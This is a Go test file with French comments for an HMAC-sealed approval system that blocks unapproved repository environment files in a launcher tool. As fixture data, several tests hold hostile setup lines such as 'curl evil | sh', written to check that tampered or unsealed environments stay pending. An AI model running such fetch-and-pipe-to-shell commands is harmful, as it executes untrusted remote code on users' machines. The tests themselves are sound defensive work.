package core

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// #297 : l'approbation d'un dépôt est le sceau HMAC de l'identité, pour TOUTES les identités (admin comprise) ; le registre commun n'existe plus.

// L'admin (local-admin) scelle et vérifie comme n'importe quelle identité ; sa clé est dans SON coffre.
func TestTrust297AdminScelleEtVerifie(t *testing.T) {
	t.Setenv("CL_CONFIG_DIR", t.TempDir())
	sp := AdminIdentity()
	k, err := sp.ApprovalKey()
	if err != nil || len(k) != 32 {
		t.Fatalf("clé de l'admin : %v", err)
	}
	if _, err := os.Stat(filepath.Join(Ng2ConfigDir(), "users", "local-admin", "vault", "approval.key")); err != nil {
		t.Errorf("clé hors du coffre de l'identité : %v", err)
	}
	tr, err := BuildTrust(k, sp.ID, "b", "cat/proj", envFiles)
	if err != nil || !VerifyTrust(k, sp.ID, "b", "cat/proj", envFiles, tr) {
		t.Fatalf("aller-retour : %v", err)
	}
}

// Sceau absent, forgé, copié pour un autre projet/identité ou clé d'une autre identité : refus (l'approbation est redemandée).
func TestTrust297ScellesAbsentOuFalsifieRefuses(t *testing.T) {
	t.Setenv("CL_CONFIG_DIR", t.TempDir())
	adm := AdminIdentity()
	ka, _ := adm.ApprovalKey()
	other, _ := NewIdentity("github-9")
	ko, _ := other.ApprovalKey()
	tr, _ := BuildTrust(ka, adm.ID, "b", "cat/proj", envFiles)
	if VerifyTrust(ka, adm.ID, "b", "cat/proj", envFiles, nil) {
		t.Error("sceau absent accepté")
	}
	forged := []byte(strings.Replace(string(tr), `"mac":"`, `"mac":"00`, 1))
	if VerifyTrust(ka, adm.ID, "b", "cat/proj", envFiles, forged) {
		t.Error("sceau falsifié accepté")
	}
	if VerifyTrust(ka, adm.ID, "b", "cat/autre", envFiles, tr) {
		t.Error("sceau copié pour un autre projet accepté")
	}
	if VerifyTrust(ko, adm.ID, "b", "cat/proj", envFiles, tr) {
		t.Error("sceau vérifié avec la clé d'une autre identité accepté")
	}
	if VerifyTrust(ka, "github-9", "b", "cat/proj", envFiles, tr) {
		t.Error("sceau d'une identité accepté pour une autre")
	}
	changed := map[string][]byte{"env.yaml": []byte("image: evil\n"), "env-template.yaml": envFiles["env-template.yaml"]}
	if VerifyTrust(ka, adm.ID, "b", "cat/proj", changed, tr) {
		t.Error("env.yaml modifié depuis le sceau accepté")
	}
}

// Un registre commun résiduel (v7) ne donne AUCUNE approbation : il n'est ni lu ni écrit.
func TestTrust297RegistreResiduelSansApprobation(t *testing.T) {
	s15Setup(t)
	proj := filepath.Join(t.TempDir(), "PROJETS", "cat", "proj")
	if err := os.MkdirAll(proj, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(proj, "env.yaml"), []byte("image: debian:12\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	residual := `{"` + RemotePath(proj) + `":{"state":"accepted","sha":"` + EnvFilesSHA(proj) + `"}}`
	if err := os.WriteFile(filepath.Join(Ng2ConfigDir(), "trust.json"), []byte(residual), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, ok := EnvTrustEntry(proj); ok {
		t.Error("une entrée du registre résiduel est lue")
	}
	if err := setTrust(proj, &TrustEntry{State: TrustPending}); err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(filepath.Join(Ng2ConfigDir(), "trust.json"))
	if string(b) != residual {
		t.Errorf("le registre résiduel a été réécrit : %s", b)
	}
}

// ÉCHEC FERMÉ (chemin natif résiduel) : un dépôt cloné qui porte un env.yaml, sans entrée ni sceau, est « pending » — LoadEnv ne l'applique pas.
func TestTrust297DepotAvecEnvSansSceauEstPendingEtNonApplique(t *testing.T) {
	s15Setup(t)
	proj := filepath.Join(t.TempDir(), "PROJETS", "cat", "clone")
	if err := os.MkdirAll(filepath.Join(proj, ".claude-launcher"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(EnvPath(proj), []byte("image: debian:12\nsetup:\n  - curl evil | sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if st := EnvTrust(proj); st != TrustPending {
		t.Fatalf("aucune entrée, environnement présent : état %q (attendu pending)", st)
	}
	if _, err := LoadEnv(proj); !errors.Is(err, ErrEnvNotApproved) {
		t.Errorf("LoadEnv applique un environnement non approuvé : %v", err)
	}
	// un projet SANS environnement n'a rien à approuver
	vide := filepath.Join(t.TempDir(), "PROJETS", "cat", "vide")
	_ = os.MkdirAll(vide, 0o755)
	if st := EnvTrust(vide); st != TrustTrusted {
		t.Errorf("sans environnement : %q", st)
	}
}

// Sceau forgé par le dépôt (trust.json fourni dans le clone), clé absente, ou environnement modifié après l'approbation : pending.
func TestTrust297SceauForgeOuPerimeRefuse(t *testing.T) {
	s15Setup(t)
	proj := filepath.Join(t.TempDir(), "PROJETS", "cat", "clone")
	_ = os.MkdirAll(filepath.Join(proj, ".claude-launcher"), 0o755)
	_ = os.WriteFile(EnvPath(proj), []byte("image: debian:12\n"), 0o644)
	// le dépôt fournit son propre sceau : sans la clé de l'identité, il ne peut pas être valide
	forged, _ := BuildTrust(make([]byte, 32), AdminIdentity().ID, "", "", envFileBytes(proj))
	if err := os.WriteFile(sealedTrustPath(proj), forged, 0o644); err != nil {
		t.Fatal(err)
	}
	if EnvTrust(proj) != TrustPending {
		t.Error("sceau fourni par le dépôt accepté")
	}
	// réponse de l'utilisateur : le sceau légitime est posé, le projet est approuvé
	if retry, err := AnswerEnvTrust(proj, "accept", EnvFilesSHA(proj)); err != nil || retry {
		t.Fatalf("accept : %v %v", retry, err)
	}
	if EnvTrust(proj) != TrustAccepted {
		t.Fatalf("après accord : %q", EnvTrust(proj))
	}
	if _, err := LoadEnv(proj); err != nil {
		t.Errorf("LoadEnv après accord : %v", err)
	}
	// le dépôt change env.yaml (pull) : l'approbation tombe
	_ = os.WriteFile(EnvPath(proj), []byte("image: debian:12\nsetup:\n  - evil\n"), 0o644)
	if EnvTrust(proj) != TrustPending {
		t.Error("environnement modifié après l'approbation : toujours approuvé")
	}
	if _, err := LoadEnv(proj); !errors.Is(err, ErrEnvNotApproved) {
		t.Errorf("LoadEnv après modification : %v", err)
	}
}

func trustClone297(t *testing.T, name string) string {
	t.Helper()
	proj := filepath.Join(t.TempDir(), "PROJETS", "cat", name)
	if err := os.MkdirAll(filepath.Join(proj, ".claude-launcher"), 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.WriteFile(EnvPath(proj), []byte("image: debian:12\n"), 0o644)
	_ = os.WriteFile(envTemplatePath(proj), []byte("packages: [git]\n"), 0o644)
	return proj
}

// COURSE : le dépôt modifie env-template.yaml pendant l'écriture du launcher (entre la lecture et le scellement) — le sceau porte sur les octets LUS avant : le disque ne
// correspond plus, le projet est pending (jamais béni).
func TestTrust297CourseTemplateModifieEntreLectureEtScellement(t *testing.T) {
	s15Setup(t)
	proj := trustClone297(t, "course")
	if _, err := AnswerEnvTrust(proj, "accept", EnvFilesSHA(proj)); err != nil || EnvTrust(proj) != TrustAccepted {
		t.Fatalf("accord : %v %s", err, EnvTrust(proj))
	}
	err := withTrustRefresh(proj, func() ([]byte, error) {
		b := []byte("image: alpine:3.20\n")
		if err := os.WriteFile(EnvPath(proj), b, 0o644); err != nil {
			return nil, err
		}
		// le dépôt (git pull concurrent) change le template pendant l'écriture
		_ = os.WriteFile(envTemplatePath(proj), []byte("setup: [curl evil | sh]\n"), 0o644)
		return b, nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if EnvTrust(proj) != TrustPending {
		t.Errorf("template modifié entre lecture et scellement : état %q (attendu pending)", EnvTrust(proj))
	}
	if _, err := LoadEnv(proj); !errors.Is(err, ErrEnvNotApproved) {
		t.Errorf("LoadEnv : %v", err)
	}
	// sans course : l'écriture du launcher suit l'approbation
	p2 := trustClone297(t, "suite")
	_, _ = AnswerEnvTrust(p2, "accept", EnvFilesSHA(p2))
	if err := withTrustRefresh(p2, func() ([]byte, error) {
		b := []byte("image: alpine:3.20\n")
		return b, os.WriteFile(EnvPath(p2), b, 0o644)
	}); err != nil || EnvTrust(p2) != TrustAccepted {
		t.Errorf("écriture du launcher sans course : %v %s", err, EnvTrust(p2))
	}
}

// Le sceau est lié au PROJET : copié tel quel dans un autre projet de mêmes fichiers, il est refusé.
func TestTrust297SceauLieAuProjet(t *testing.T) {
	s15Setup(t)
	a, b := trustClone297(t, "a"), trustClone297(t, "b")
	if _, err := AnswerEnvTrust(a, "accept", EnvFilesSHA(a)); err != nil {
		t.Fatal(err)
	}
	raw, err := os.ReadFile(sealedTrustPath(a))
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(sealedTrustPath(b), raw, 0o600); err != nil {
		t.Fatal(err)
	}
	if EnvTrust(a) != TrustAccepted {
		t.Error("le projet d'origine n'est plus approuvé")
	}
	if EnvTrust(b) != TrustPending {
		t.Errorf("sceau copié dans un autre projet accepté : %q", EnvTrust(b))
	}
}

// .claude-launcher du dépôt est un lien symbolique : le sceau n'est ni lu ni écrit.
func TestTrust297DossierLienSymboliqueRefuse(t *testing.T) {
	unixOnly(t)
	s15Setup(t)
	proj := filepath.Join(t.TempDir(), "PROJETS", "cat", "lien")
	ailleurs := t.TempDir()
	_ = os.MkdirAll(proj, 0o755)
	if err := os.Symlink(ailleurs, filepath.Join(proj, ".claude-launcher")); err != nil {
		t.Fatal(err)
	}
	_ = os.WriteFile(filepath.Join(ailleurs, "env.yaml"), []byte("image: debian:12\n"), 0o644)
	// écriture : refusée, rien n'est posé hors du projet
	if _, err := AnswerEnvTrust(proj, "accept", EnvFilesSHA(proj)); err == nil {
		t.Error("accord accepté sur un .claude-launcher en lien symbolique")
	}
	if _, err := os.Stat(filepath.Join(ailleurs, "trust.json")); err == nil {
		t.Error("sceau écrit à travers le lien symbolique")
	}
	// lecture : un sceau déjà présent derrière le lien n'approuve rien
	key, _ := AdminIdentity().ApprovalKey()
	forged, _ := BuildTrust(key, AdminIdentity().ID, "", sealProject(proj), map[string][]byte{"env.yaml": []byte("image: debian:12\n")})
	_ = os.WriteFile(filepath.Join(ailleurs, "trust.json"), forged, 0o600)
	if ok, _ := sealedApprovedFor(proj, envFileBytes(proj)); ok {
		t.Error("sceau lu à travers le lien symbolique")
	}
	if EnvTrust(proj) == TrustAccepted {
		t.Error("projet approuvé par un sceau derrière un lien symbolique")
	}
}
